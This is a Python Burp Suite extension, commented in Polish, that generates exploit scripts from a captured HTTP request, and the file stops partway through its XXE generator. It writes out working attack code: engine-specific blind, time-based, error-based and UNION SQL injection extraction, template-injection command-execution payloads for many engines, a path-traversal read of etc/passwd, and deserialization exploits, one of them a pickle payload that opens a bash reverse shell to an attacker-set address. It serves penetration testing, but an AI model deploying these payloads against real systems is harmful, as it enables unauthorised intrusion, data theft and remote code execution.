# -*- coding: utf-8 -*-
"""
Copy As Python-Requests NG - rozszerzenie Burpa (Jython 2.7).

Rozbudowane "Copy As Python-Requests" (BApp Silent Signal / PortSwigger). Robi to, co
oryginal - przepisuje wyklikany request na kod requests w Pythonie 3 - i doklada do tego
szkielet pod konkretny typ podatnosci: petle ekstrakcji, pomiar czasu, miejsce na payload.

Samo NIE eksploatuje i nie skanuje. Oddaje gotowy szkielet; logike specyficzna dla celu
(zapytanie, wyrocznia, kontekst wstrzykniecia) dopisujesz w liniach oznaczonych ZMIEN.

Uzycie: zaznacz miejsce payloadu znakami \u00a7...\u00a7 (jak w Intruderze) albo myszka w edytorze,
potem prawy przycisk -> Extensions -> Copy as Python (NG) -> <typ>. Rozszerzenie wpina Twoj
prawdziwy request: metode, sciezke, parametry, naglowki, ciasteczka, a payload koduje zaleznie
od miejsca (sciezka / query / formularz / JSON).

Typy (dla SQLi/SSTI jeszcze silnik):

  blind SQLi boolean (response)   odpowiedz rozni sie dla PRAWDA/FALSZ
  blind SQLi boolean (state)      odpowiedz identyczna - czytasz STAN rekordu (np. konto aktywne/zablokowane)
  blind SQLi czasowy              zero roznic - mierzysz czas (sleep)
  error-based SQLi                wynik wyciekany w komunikacie bledu
  UNION SELECT                    wynik widoczny w odpowiedzi
  SSTI -> RCE                     zapis szablonu + wyzwalacz, silnik: thymeleaf/freemarker/velocity/jinja2/twig/erb/smarty
  path traversal / LFI            odczyt pliku, jeden payload z analizy filtra - niezalezny od silnika

Silniki SQL: mysql, postgres, mssql, oracle, sqlite. Klocki (SUBSTRING/SUBSTR, ASCII/UNICODE,
LENGTH/LEN, sleep, concat, error) dobierane automatycznie. PostgreSQL i MySQL sprawdzone
na zywo; MSSQL/Oracle/SQLite wg dokumentacji - potwierdz pierwszymi dwoma testami na celu.

Instalacja: Extensions -> Installed -> Add -> Python -> ten plik.
Wymaga ustawionego Jythona (Settings -> Extensions -> Python environment).
"""
import re

try:
    from urllib import unquote, unquote_plus
except ImportError:
    from urllib.parse import unquote, unquote_plus

try:
    text_type = unicode  # noqa: F821
except NameError:
    text_type = str

MARK = u"\u00a7"


# ---------------------------------------------------------------- parsowanie zadania

def split_message(msg):
    msg = msg or u""
    sep = u"\r\n\r\n" if u"\r\n\r\n" in msg else (u"\n\n" if u"\n\n" in msg else None)
    if sep:
        head, body = msg.split(sep, 1)
    else:
        head, body = msg, u""
    lines = re.split(u"\r?\n", head)
    headers = []
    for line in lines[1:]:
        if u":" in line:
            k, v = line.split(u":", 1)
            headers.append((k.strip(), v.strip()))
    return (lines[0] if lines else u""), headers, body


def header(headers, name):
    for k, v in headers:
        if k.lower() == name.lower():
            return v
    return None


NOISE = set([
    "host", "content-length", "connection", "user-agent", "accept", "accept-language",
    "accept-encoding", "cache-control", "pragma", "upgrade-insecure-requests", "origin",
    "referer", "priority", "te", "dnt", "sec-fetch-site", "sec-fetch-mode", "sec-fetch-dest",
    "sec-fetch-user", "sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
])


class Req(object):
    """Rozlozone zadanie; wie, w ktorej czesci stoi znacznik \u00a7."""

    def __init__(self, protocol, host, port, request):
        request = (request or u"").replace(u"\u00c2\u00a7", MARK)
        first, self.headers, self.body = split_message(request)
        parts = first.split(u" ")
        self.method = (parts[0] or u"GET").upper()
        target = parts[1] if len(parts) > 1 else u"/"
        if u"://" in target:
            target = u"/" + target.split(u"://", 1)[1].split(u"/", 1)[-1]
        if u"?" in target:
            self.path, self.query = target.split(u"?", 1)
        else:
            self.path, self.query = target, None
        default = (protocol == u"http" and int(port) == 80) or \
                  (protocol == u"https" and int(port) == 443)
        self.base = u"%s://%s" % (protocol, host) if default else u"%s://%s:%d" % (protocol, host, int(port))
        self.protocol = protocol
        self.ctype = (header(self.headers, u"Content-Type") or u"").lower()
        self.spot = self._find_spot()

    def _find_spot(self):
        if MARK in self.path:
            return u"path"
        if self.query and MARK in self.query:
            return u"query"
        if self.body and MARK in self.body:
            return u"body"
        return None

    def cookies(self):
        c = header(self.headers, u"Cookie")
        out = []
        if c:
            for part in c.split(u";"):
                if u"=" in part:
                    k, v = part.strip().split(u"=", 1)
                    out.append((k, v))
        return out

    def extra_headers(self):
        out = []
        for k, v in self.headers:
            lk = k.lower()
            if lk in NOISE or lk == u"content-type" or lk == u"cookie":
                continue
            out.append((k, v))
        return out


# ---------------------------------------------------------------- helpery Pythona

def pystr(s):
    out = [u'"']
    for ch in s:
        o = ord(ch)
        if ch == u"\\":
            out.append(u"\\\\")
        elif ch == u'"':
            out.append(u'\\"')
        elif ch == u"\n":
            out.append(u"\\n")
        elif ch == u"\r":
            out.append(u"\\r")
        elif o < 32 or o == 127:
            out.append(u"\\x%02x" % o)
        elif o > 126:
            out.append(u"\\u%04x" % o)
        else:
            out.append(ch)
    out.append(u'"')
    return u"".join(out)


def pairs(text):
    out = []
    for chunk in (text or u"").split(u"&"):
        if not chunk:
            continue
        k, v = (chunk.split(u"=", 1) + [u""])[:2]
        out.append((k, v))
    return out


def clean(text):
    return (text or u"").replace(MARK, u"")


# ---------------------------------------------------------------- budowa wywolania requests

def build_request_call(req, placeholder, func_indent=u"    "):
    """Zwraca linie 'r = s.<method>(...)' z miejscem wstrzykniecia tam, gdzie stoi \u00a7.
    placeholder to wyrazenie Pythona wstawiane w miejsce wstrzykniecia (np. 'inj').
    Tresc zaznaczona miedzy \u00a7...\u00a7 (przykladowa wartosc) jest USUWANA i zastepowana
    placeholderem - niezaleznie od tego, ile znakow zaznaczyles."""
    # URL (sciezke requests nie koduje za nas -> quote na fragmencie wstrzyknietym)
    if MARK in req.path:
        path_expr = u"BASE + " + _val_expr_raw(req.path, placeholder, path=True)
    else:
        path_expr = u"BASE + " + pystr(req.path)
    args = [path_expr]

    # query
    if req.query is not None:
        if all(u"=" in c for c in req.query.split(u"&") if c):
            items = []
            for k, v in pairs(req.query):
                kk = pystr(clean(unquote_plus(k)))
                # w params requests koduje wartosci samo -> bez quote (ale \u00a7 zostaje placeholderem)
                items.append(kk + u": " + _val_expr(unquote_plus(v), placeholder))
            args.append(u"params={" + u", ".join(items) + u"}")
        else:
            args[0] = args[0] + u" + \"?\" + " + _val_expr_raw(req.query, placeholder, path=True)

    # body
    if req.body:
        if u"application/x-www-form-urlencoded" in req.ctype:
            items = []
            for k, v in pairs(req.body):
                items.append(pystr(clean(unquote_plus(k))) + u": " + _val_expr(unquote_plus(v), placeholder))
            args.append(u"data={" + u", ".join(items) + u"}")
        elif u"json" in req.ctype:
            body_expr = pystr(clean(req.body))
            if MARK in req.body:
                body_expr = _val_expr_raw(req.body, placeholder, path=False)
            args.append(u"data=" + body_expr)
            args.append(u"headers={\"Content-Type\": \"application/json\"}")
        else:
            args.append(u"data=" + _val_expr_raw(req.body, placeholder, path=False))

    extra = req.extra_headers()
    if extra:
        args.append(u"headers={" + u", ".join(
            pystr(k) + u": " + pystr(clean(v)) for k, v in extra) + u"}")
    args.append(u"timeout=20")
    args.append(u"allow_redirects=False")

    method = req.method.lower()
    if method not in (u"get", u"post", u"put", u"delete", u"patch", u"head", u"options"):
        head = u"r = s.request(%s, " % pystr(req.method) + args[0] + u","
    else:
        head = u"r = s.%s(" % method + args[0] + u","
    lines = [func_indent + head]
    for a in args[1:]:
        lines.append(func_indent + u"      " + a + u",")
    lines[-1] = lines[-1].rstrip(u",") + u")"
    return u"\n".join(lines)


def _val_expr(value, placeholder):
    """Wartosc parametru z ewentualnym \u00a7 -> wyrazenie Pythona (bez dodatkowego kodowania;
    requests samo koduje params/data)."""
    if MARK not in value:
        return pystr(value)
    segs = value.split(MARK)
    out = []
    for i, seg in enumerate(segs):
        if i % 2 == 1:
            out.append(placeholder)
        elif seg:
            out.append(pystr(seg))
    return u" + ".join(out) if out else pystr(u"")


def _val_expr_raw(value, placeholder, path):
    """Jak wyzej, ale fragment wstrzykniecia kodujemy quote() (query string / sciezka /
    surowe cialo, ktorego requests nie koduje za nas)."""
    if MARK not in value:
        return pystr(value)
    segs = value.split(MARK)
    out = []
    for i, seg in enumerate(segs):
        if i % 2 == 1:
            out.append(u"quote(%s, safe=\"\")" % placeholder)
        elif seg:
            out.append(pystr(seg))
    return u" + ".join(out) if out else pystr(u"")


# ---------------------------------------------------------------- naglowek kazdego skryptu

def preamble(req, needs_quote=True, needs_time=False, needs_re=False):
    out = [u"#!/usr/bin/env python3",
           u"# Szkielet wygenerowany z zadania Burpa. Uzupelnij miejsca ZMIEN.",
           u"import sys"]
    if needs_time:
        out.append(u"import time")
    if needs_re:
        out.append(u"import re")
    out.append(u"import requests")
    if needs_quote:
        out.append(u"from urllib.parse import quote")
    out.append(u"import urllib3")
    out.append(u"")
    out.append(u"urllib3.disable_warnings()")
    out.append(u"")
    out.append(u"BASE = sys.argv[1].rstrip(\"/\") if len(sys.argv) > 1 else %s" % pystr(req.base))
    out.append(u"s = requests.Session()")
    out.append(u"s.verify = False")
    out.append(u"# s.proxies = {\"http\": \"http://127.0.0.1:8080\", \"https\": \"http://127.0.0.1:8080\"}")
    for k, v in req.cookies():
        out.append(u"s.cookies.set(%s, %s)" % (pystr(k), pystr(v)))
    return out


def spot_comment(req):
    if req.spot is None:
        return (u"# UWAGA: nie zaznaczyles miejsca wstrzykniecia. Wstaw znak \u00a7 z obu stron\n"
                u"# wstrzykiwanej wartosci (albo zaznacz ja myszka w edytorze) i wygeneruj ponownie.")
    gdzie = {u"path": u"w sciezce URL", u"query": u"w parametrze query", u"body": u"w ciele zadania"}[req.spot]
    return u"# Miejsce wstrzykniecia wykryte %s." % gdzie


# ---------------------------------------------------------------- generatory per typ


# Klocki SQL per silnik. Potwierdzone na zywo: PostgreSQL 10, MySQL 5.7.
# MSSQL i Oracle - skladnia wg dokumentacji, sprawdz na celu (pierwsze 2 testy).
ENGINES = {
    u"mysql": {
        u"len": u"LENGTH((%s))",                       # dlugosc tekstu
        u"chr_code": u"ASCII(SUBSTRING((%s),%s,1))",    # kod ASCII znaku na pozycji
        u"concat": u"CONCAT(%s)",                        # laczenie kolumn w UNION
        u"string_from_code": u"CHAR(%d)",               # znak z kodu, bez cudzyslowow
        u"charset": u"0123456789abcdefABCDEF-_",        # podpowiedz, nie ograniczenie
        u"time_body": u"IF((%s),SLEEP(%s),0)",          # srodek: warunek -> usypia
        u"comment": u"-- -",
        u"error": u"AND extractvalue(1,concat(0x7e,(%s)))",   # blad zawiera 0x7e + wynik
        u"error_rx": u"~(.*?)(?:'|$)",
    },
    u"postgres": {
        u"len": u"LENGTH((%s))",
        u"chr_code": u"ASCII(SUBSTRING((%s),%s,1))",
        u"concat": u"%s",                               # laczysz operatorem || w SHOW_COL
        u"string_from_code": u"CHR(%d)",
        u"charset": u"0123456789abcdefABCDEF-_",
        u"time_body": u"CASE WHEN (%s) THEN pg_sleep(%s) ELSE pg_sleep(0) END",
        u"comment": u"-- ",
        u"error": u"AND 1=CAST((%s) AS INT)",           # blad rzutowania pokazuje wynik
        u"error_rx": u'"([^"]+)"',
    },
    u"mssql": {
        u"len": u"LEN((%s))",
        u"chr_code": u"ASCII(SUBSTRING((%s),%s,1))",
        u"concat": u"%s",                               # laczysz operatorem + w SHOW_COL
        u"string_from_code": u"CHAR(%d)",
        u"charset": u"0123456789abcdefABCDEF-_",
        u"time_body": u"IF (%s) WAITFOR DELAY %s",      # uwaga: '0:0:N', patrz nizej
        u"comment": u"-- ",
        u"error": u"AND 1=CONVERT(INT,(%s))",
        u"error_rx": u"value '([^']+)'",
    },
    u"oracle": {
        u"len": u"LENGTH((%s))",
        u"chr_code": u"ASCII(SUBSTR((%s),%s,1))",       # Oracle: SUBSTR, nie SUBSTRING
        u"concat": u"%s",                               # laczysz operatorem || w SHOW_COL
        u"string_from_code": u"CHR(%d)",
        u"charset": u"0123456789abcdefABCDEF-_",
        u"time_body": u"CASE WHEN (%s) THEN DBMS_PIPE.RECEIVE_MESSAGE(CHR(90),%s) ELSE 0 END",
        u"comment": u"-- ",
        u"error": u"AND 1=CTXSYS.DRITHSX.SN(1,(%s))",
        u"error_rx": u"'([^']+)'",
    },
    u"sqlite": {
        u"len": u"LENGTH((%s))",
        u"chr_code": u"UNICODE(SUBSTR((%s),%s,1))",     # SQLite: UNICODE + SUBSTR
        u"concat": u"%s",                               # operator ||
        u"string_from_code": u"CHAR(%d)",
        u"charset": u"0123456789abcdefABCDEF-_",
        u"time_body": None,                             # brak funkcji sleep
        u"comment": u"-- ",
        u"error": None,
        u"error_rx": None,
    },
}

ENGINE_ORDER = [u"mysql", u"postgres", u"mssql", u"oracle", u"sqlite"]


def _extract_binary(eng):
    """Generuje extract() uzywajace funkcji wlasciwych dla silnika."""
    e = ENGINES[eng]
    len_tpl = e[u"len"] % u"\" + query + \""
    chr_tpl = e[u"chr_code"] % (u"\" + query + \"", u"\" + str(pos) + \"")
    return u"\n".join([
        u"# funkcje SQL dobrane pod %s" % eng,
        u"def _len_cond(query, n):",
        u"    return \"%s>=\" + str(n)" % len_tpl,
        u"",
        u"def _chr_cond(query, pos, n):",
        u"    return \"%s>=\" + str(n)" % chr_tpl.replace(u"\" + query + \"", u"\" + query + \"", 1),
        u"",
        u"",
        u"def extract(query, max_len=256):",
        u"    \"\"\"Wyszukiwanie binarne: najpierw dlugosc, potem kod znaku na kazdej pozycji.",
        u"    ok. 7 pytan na znak. oracle(cond) musi zwracac bool.\"\"\"",
        u"    lo, hi = 0, max_len",
        u"    while lo < hi:",
        u"        mid = (lo + hi + 1) // 2",
        u"        if oracle(_len_cond(query, mid)):",
        u"            lo = mid",
        u"        else:",
        u"            hi = mid - 1",
        u"    out = \"\"",
        u"    for pos in range(1, lo + 1):",
        u"        a, b = 32, 126",
        u"        while a < b:",
        u"            mid = (a + b + 1) // 2",
        u"            if oracle(_chr_cond(query, pos, mid)):",
        u"                a = mid",
        u"            else:",
        u"                b = mid - 1",
        u"        out += chr(a)",
        u"        print(\"\\r[*] \" + out, end=\"\", flush=True)",
        u"    print()",
        u"    return out",
    ])


# ---------------------------------------------------------------- generatory per typ

def gen_blind_bool_response(req, eng):
    call = build_request_call(req, u"inj")
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# blind SQLi (boolean), silnik: %s. Odpowiedz rozni sie dla PRAWDA/FALSZ." % eng, u"",
            u"QUERY = \"SELECT CHANGE_ME\"            # ZMIEN: co wyciagasz (bez cudzyslowow w srodku)",
            u"BASE_VALUE = \"1\"                       # ZMIEN: poprawna wartosc parametru",
            u"TRUE_MARKER = \"CHANGE_ME\"              # ZMIEN: tekst w odpowiedzi tylko dla PRAWDY",
            u"", u"",
            u"def oracle(cond):",
            u"    \"\"\"PRAWDA, gdy odpowiedz zawiera TRUE_MARKER.\"\"\"",
            u"    inj = BASE_VALUE + \" AND \" + cond",
            call,
            u"    return TRUE_MARKER in r.text",
            u"", u"",
            _extract_binary(eng),
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    assert oracle(\"1=1\") and not oracle(\"1=2\"), \"wyrocznia nie rozroznia PRAWDY/FALSZU\"",
            u"    print(\"[+] \" + extract(QUERY))"]
    return u"\n".join(out)


def gen_blind_bool_state(req, eng):
    call = build_request_call(req, u"inj")
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# blind SQLi STAN, silnik: %s. Odpowiedz identyczna - wynik ze stanu rekordu." % eng, u"",
            u"QUERY = \"SELECT CHANGE_ME\"            # ZMIEN: co wyciagasz (bez cudzyslowow w srodku)",
            u"BASE_VALUE = \"CHANGE_ME\"               # ZMIEN: id rekordu pomocniczego, ktorym sterujesz",
            u"RESET_URL = \"/CHANGE_ME\"               # ZMIEN: akcja ustawiajaca stan wyjsciowy",
            u"CHECK_URL = \"/CHANGE_ME\"               # ZMIEN: trasa, ktora odczytuje stan rekordu",
            u"TRUE_MARKER = 'CHANGE_ME'               # ZMIEN: tekst w CHECK_URL dla stanu 'zmieniony'",
            u"EXTRA = {}                              # ZMIEN: wspolne dane do kazdego zadania (np. klucz)",
            u"", u"",
            u"_dirty = True   # pierwsze pytanie tez zaczyna sie od resetu",
            u"", u"",
            u"def oracle(cond):",
            u"    global _dirty",
            u"    if _dirty:",
            u"        s.post(BASE + RESET_URL, data=EXTRA, timeout=20)",
            u"    inj = BASE_VALUE + \" AND \" + cond",
            call,
            u"    _dirty = TRUE_MARKER in s.get(BASE + CHECK_URL, params=EXTRA, timeout=20).text",
            u"    return _dirty",
            u"", u"",
            _extract_binary(eng),
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(\"[+] \" + extract(QUERY))"]
    return u"\n".join(out)


def gen_blind_time(req, eng):
    e = ENGINES[eng]
    if e[u"time_body"] is None:
        return (u"# %s nie ma funkcji usypiajacej - atak czasowy nie ma zastosowania.\n"
                u"# Uzyj wariantu boolean (response albo state)." % eng)
    call = build_request_call(req, u"payload")
    # sredni czas: pg_sleep(SLEEP) / SLEEP(SLEEP); MSSQL ma format czasu, Oracle sekundy
    if eng == u"mssql":
        body = u"\"IF (\" + cond + \") WAITFOR DELAY \" + \"'0:0:\" + str(SLEEP) + \"'\""
        baseline_hint = u"# MSSQL: zapytania stackowane (;). WAITFOR tylko gdy warunek PRAWDA - brak ELSE."
    else:
        body = u"PREFIX + \"%s\" + SUFFIX" % (e[u"time_body"] % (u"\" + cond + \"", u"\" + str(SLEEP) + \""))
        baseline_hint = u""
    out = preamble(req, needs_time=True)
    out += [u"", spot_comment(req),
            u"# blind SQLi czasowy, silnik: %s. Zero roznic w odpowiedzi - mierzysz czas." % eng, u"",
            u"QUERY = \"SELECT CHANGE_ME\"            # ZMIEN",
            u"PREFIX = \"1 AND \"                      # ZMIEN: jak domknac pierwotne zapytanie",
            u"SUFFIX = \" %s\"                         # ZMIEN: komentarz na koncu" % e[u"comment"],
            u"SLEEP = 3                               # ZMIEN: 3-5 s przy wolnym laczu",
            baseline_hint,
            u"_baseline = None",
            u"", u"",
            u"def _send(cond):",
            u"    payload = %s" % body,
            call,
            u"    return r.elapsed.total_seconds()",
            u"", u"",
            u"def oracle(cond):",
            u"    \"\"\"PRAWDA, gdy czas > baseline + SLEEP/2.\"\"\"",
            u"    global _baseline",
            u"    if _baseline is None:",
            u"        _baseline = _send(\"1=1\") - SLEEP",
            u"    return _send(cond) > _baseline + SLEEP / 2.0",
            u"", u"",
            _extract_binary(eng),
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(\"[+] \" + extract(QUERY))"]
    return u"\n".join(x for x in out if x is not None)


def gen_union(req, eng):
    e = ENGINES[eng]
    call = build_request_call(req, u"payload")
    if eng == u"mysql":
        show = u"\"CONCAT('\" + MARK + \"',(\" + expr + \"),'\" + MARK + \"')\""
    else:
        show = u"\"'\" + MARK + \"'||(\" + expr + \")||'\" + MARK + \"'\"   # || - laczenie w %s" % eng
    out = preamble(req, needs_re=True)
    out += [u"", spot_comment(req),
            u"# UNION SELECT, silnik: %s. Wynik widoczny w odpowiedzi." % eng, u"",
            u"COLS = 5                                # ZMIEN: liczba kolumn pierwotnego SELECT",
            u"SHOW_COL = 0                            # ZMIEN: ktora kolumna (od 0) widoczna",
            u"PREFIX = \"' \"                          # ZMIEN: jak domknac pierwotne zapytanie",
            u"SUFFIX = \" %s\"                         # ZMIEN: komentarz ucinajacy reszte" % e[u"comment"],
            u"MARK = \"zZq\"",
            u"", u"",
            u"def payload_for(expr):",
            u"    cols = [\"NULL\"] * COLS",
            u"    cols[SHOW_COL] = %s" % show,
            u"    return PREFIX + \"UNION ALL SELECT \" + \",\".join(cols) + SUFFIX",
            u"", u"",
            u"def dump(expr):",
            u"    payload = payload_for(expr)",
            call,
            u"    return re.findall(MARK + \"(.*?)\" + MARK, r.text, re.S)",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(dump(\"SELECT CHANGE_ME\"))     # ZMIEN: dowolne wyrazenie zwracajace tekst"]
    return u"\n".join(out)


def gen_error(req, eng):
    e = ENGINES[eng]
    if e[u"error"] is None:
        return u"# %s - error-based bez typowego jednolinijkowca. Uzyj boolean albo time." % eng
    call = build_request_call(req, u"inj")
    out = preamble(req, needs_re=True)
    out += [u"", spot_comment(req),
            u"# error-based SQLi, silnik: %s. Wynik wyciekany w komunikacie bledu." % eng, u"",
            u"QUERY = \"SELECT CHANGE_ME\"            # ZMIEN: wyrazenie zwracajace tekst",
            u"BASE_VALUE = \"1\"                       # ZMIEN: poprawna wartosc parametru",
            u"", u"",
            u"def leak(query):",
            u"    inj = BASE_VALUE + \" \" + \"%s\"" % (e[u"error"] % u"\" + query + \""),
            call,
            u"    m = re.search(%s, r.text)" % pystr(e[u"error_rx"]),
            u"    return m.group(1) if m else None",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    # MySQL extractvalue ucina wynik do 32 znakow - dla dluzszych uzyj SUBSTRING(query,N,32)",
            u"    print(\"[+] \" + str(leak(QUERY)))"]
    return u"\n".join(out)


def gen_traversal(req, eng=None):
    call = build_request_call(req, u"value")
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# path traversal, silnik: odczyt pliku. Miejsce z zadania (zaznaczone §).", u"",
            u"def read_file(target):",
            u"    value = \"....//\" * 8 + target       # ZMIEN: jedno obejscie z analizy filtra (jak 'inj' przy SQLi)",
            call,
            u"    return r.status_code, r.content",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    st, data = read_file(\"etc/passwd\")   # ZMIEN: docelowy plik",
            u"    print(\"[*] status:\", st)",
            u"    sys.stdout.buffer.write(data)"]
    return u"\n".join(out)


# Szablony SSTI per silnik. {CMD} = polecenie. Test rozpoznawczy wpisujesz sam (np. 7*7).
SSTI_ENGINES = {
    u"thymeleaf": (u"Thymeleaf / Spring (Java). exec() bez powloki -> bez | > spacji.",
                   u"<p th:text=\"${T(java.lang.Runtime).getRuntime().exec('CMD')}\">x</p>"),
    u"freemarker": (u"Freemarker (Java).",
                    u"<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"CMD\")}"),
    u"velocity": (u"Velocity (Java).",
                  u"#set($e=$class.inspect(\"java.lang.Runtime\").type.getRuntime().exec(\"CMD\"))"),
    u"jinja2": (u"Jinja2 / Flask (Python).",
                u"{{ cycler.__init__.__globals__.os.popen('CMD').read() }}"),
    u"twig": (u"Twig (PHP).",
              u"{{ ['CMD']|map('system')|join }}"),
    u"erb": (u"ERB (Ruby).",
             u"<%= `CMD` %>"),
    u"smarty": (u"Smarty (PHP).",
                u"{system('CMD')}"),
    u"ejs": (u"EJS (Node). Czesto w aplikacjach Express.",
             u"<%= global.process.mainModule.require('child_process').execSync('CMD') %>"),
    u"pug": (u"Pug/Jade (Node).",
             u"= global.process.mainModule.require('child_process').execSync('CMD')"),
    u"handlebars": (u"Handlebars (Node) - przez konstruktor.",
                    u"{{#with \"constructor\"}}{{#with split}}{{/with}}{{/with}}  # ZMIEN: pelny gadzet Handlebars"),
}

SSTI_ORDER = [u"thymeleaf", u"freemarker", u"velocity", u"jinja2", u"ejs", u"pug", u"handlebars", u"twig", u"erb", u"smarty"]


def gen_ssti(req, eng=None):
    eng = eng or u"thymeleaf"
    note, tpl = SSTI_ENGINES[eng]
    call = build_request_call(req, u"payload")
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# SSTI (%s): zapis szablonu + osobny wyzwalacz, ktory go renderuje. To zadanie to ZAPIS." % eng,
            u"# %s" % note,
            u"# Jesli render jest NATYCHMIASTOWY (ta sama odpowiedz), pomin trigger() i czytaj r z save().",
            u"", u"",
            u"TRIGGER_URL = \"/CHANGE_ME\"             # ZMIEN: akcja renderujaca szablon (gdy render odroczony)",
            u"TRIGGER_DATA = {\"CHANGE_ME\": \"x\"}      # ZMIEN: dane wyzwalacza",
            u"TPL = %s" % pystr(tpl),
            u"", u"",
            u"def save(cmd):",
            u"    payload = TPL.replace(\"CMD\", cmd)",
            call,
            u"    return r",
            u"", u"",
            u"def trigger():",
            u"    return s.post(BASE + TRIGGER_URL, data=TRIGGER_DATA, timeout=30, allow_redirects=False)",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    save(\"id\")                          # ZMIEN: najpierw maly test, potem revshell",
            u"    print(\"[*] trigger -> HTTP\", trigger().status_code)"]
    return u"\n".join(out)


# (etykieta, funkcja, czy_zalezy_od_silnika)
# (etykieta, funkcja, lista silnikow do podmenu albo None)


# ====================================================================================
# Pozostale klasy podatnosci. Payloady wg publicznej dokumentacji i PayloadsAllTheThings.
# Kazdy generator wpina Twoj request przez build_request_call i zostawia pola ZMIEN.
# ====================================================================================

def _hdr(req, extra_imports=()):
    return preamble(req, needs_quote=True, needs_re=(u"re" in extra_imports),
                    needs_time=(u"time" in extra_imports))


def gen_deser_pickle(req, eng=None):
    call = build_request_call(req, u"token")
    out = preamble(req)
    out = [l for l in out if not l.startswith(u"import requests")]
    out = ([u"#!/usr/bin/env python3",
            u"# Niepodpisany pickle w cookie/tokenie (Python). base64(pickle.loads) bez HMAC.",
            u"import sys", u"import os", u"import base64", u"import pickle", u"import requests",
            u"from urllib.parse import quote", u"import urllib3", u"",
            u"urllib3.disable_warnings()", u""]
           + out[out.index(u"") + 1:] if u"" in out else out)
    out += [u"", spot_comment(req), u"",
            u"LHOST = \"CHANGE_ME\"   # ZMIEN: Twoje IP", u"LPORT = 4444",
            u"", u"",
            u"class RCE(object):",
            u"    def __reduce__(self):",
            u"        cmd = \"bash -c 'bash -i >& /dev/tcp/\" + LHOST + \"/\" + str(LPORT) + \" 0>&1'\"",
            u"        return (os.system, (cmd,))",
            u"", u"",
            u"def forge():",
            u"    return base64.b64encode(pickle.dumps(RCE())).decode()",
            u"", u"",
            u"def send():",
            u"    token = forge()   # <- wstrzykiwany w miejsce \u00a7",
            call,
            u"    return r",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(\"[*] nasluch: nc -lvnp\", LPORT)",
            u"    print(\"[*] wyslano ->\", send().status_code)"]
    return u"\n".join(out)


def gen_deser_jsonpickle(req, eng=None):
    call = build_request_call(req, u"payload")
    out = preamble(req, needs_re=True)
    out += [u"", spot_comment(req),
            u"# jsonpickle (second-order): zapis -> osobny endpoint robi jsonpickle.decode().", u"",
            u"STORE_FIELD = \"CHANGE_ME\"              # ZMIEN: pole, ktore trafia do bazy",
            u"TRIGGER_URL = \"/CHANGE_ME\"             # ZMIEN: endpoint czytajacy wartosc (sink)",
            u"CMD = \"id\"                             # ZMIEN: polecenie / revshell",
            u"", u"",
            u"def payload():",
            u"    return '{\"py/reduce\": [{\"py/function\": \"os.system\"}, [\"' + CMD + '\"]]}'",
            u"", u"",
            u"def store():",
            u"    payload = payload()   # <- w miejsce \u00a7",
            call,
            u"    return r",
            u"", u"",
            u"def trigger():",
            u"    return s.get(BASE + TRIGGER_URL, timeout=20)",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    store(); print(\"[*] trigger ->\", trigger().status_code)"]
    return u"\n".join(out)


def gen_deser_phar(req, eng=None):
    call = build_request_call(req, u"fname")
    out = preamble(req)
    out = out[:1] + [u"# Deserializacja PHP przez Phar (phpggc). PHP < 8 deserializuje metadane archiwum.",
                     u"import subprocess", u"import os"] + out[1:]
    out += [u"", spot_comment(req),
            u"# Zbuduj archiwum: php /usr/share/phpggc/phpggc -p phar -o /tmp/x.phar <GADGET> system 'id'", u"",
            u"GADGET = \"CHANGE_ME\"                   # ZMIEN: lancuch z 'phpggc -l' (np. Monolog/RCE1)",
            u"PHAR = \"/tmp/x.phar\"",
            u"UPLOAD_FIELD = \"CHANGE_ME\"             # ZMIEN: pole pliku",
            u"ACCESS_AS = \"phar://CHANGE_ME\"         # ZMIEN: jak aplikacja dotyka pliku (phar://sciezka)",
            u"", u"",
            u"def build(cmd):",
            u"    subprocess.check_call([\"php\", \"/usr/share/phpggc/phpggc\", \"-p\", \"phar\",",
            u"                           \"-o\", PHAR, GADGET, \"system\", cmd])",
            u"    return PHAR",
            u"", u"",
            u"def upload(cmd):",
            u"    build(cmd)",
            u"    fname = os.path.basename(PHAR)   # <- w miejsce \u00a7, albo uzyj files=",
            u"    with open(PHAR, \"rb\") as f:",
            u"        files = {UPLOAD_FIELD: (fname, f.read())}",
            u"    return s.post(BASE + \"/CHANGE_ME\", files=files, timeout=20)  # ZMIEN: endpoint uploadu",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(\"[*] upload ->\", upload(\"id\").status_code)",
            u"    # potem wyzwol dostep phar:// do wgranego pliku (getimagesize/file_exists/fopen)"]
    return u"\n".join(out)


def gen_deser_dotnet(req, eng=None):
    call = build_request_call(req, u"payload")
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# Deserializacja .NET w cookie/polu (XmlSerializer/LosFormatter/BinaryFormatter).", u"",
            u"# Payload budujesz OSOBNO na Windows: ysoserial.exe -f XmlSerializer -g ObjectDataProvider",
            u"#   -c \"<komenda>\" -o base64  (grupa/formatter zalezne od sinku)",
            u"PAYLOAD_FILE = \"CHANGE_ME\"             # ZMIEN: plik z gotowym payloadem z ysoserial.net",
            u"", u"",
            u"def send():",
            u"    payload = open(PAYLOAD_FILE).read().strip()   # <- w miejsce \u00a7 (cookie/pole)",
            call,
            u"    return r",
            u"", u"",
            u"if __name__ == \"__main__\":",
            u"    print(\"[*] wyslano ->\", send().status_code)"]
    return u"\n".join(out)


def gen_xxe(req, eng=None):
    call = build_request_call(req, u"body")
    out = preamble(req)
    out += [u"", spot_comment(req),
            u"# XXE: parser XML z wlaczonymi encjami zewnetrznymi. &xxe; w polu widocznym w odpowiedzi.", u"",
            u"TARGET_FILE = \"/etc/passwd\"            # ZMIEN: plik do odczytu",
            u"# ZMIEN: dopasuj element, w ktorym aplikacja odbija wartosc.",
            u"TPL = ('<?xml version=\"1.0\"?>'",
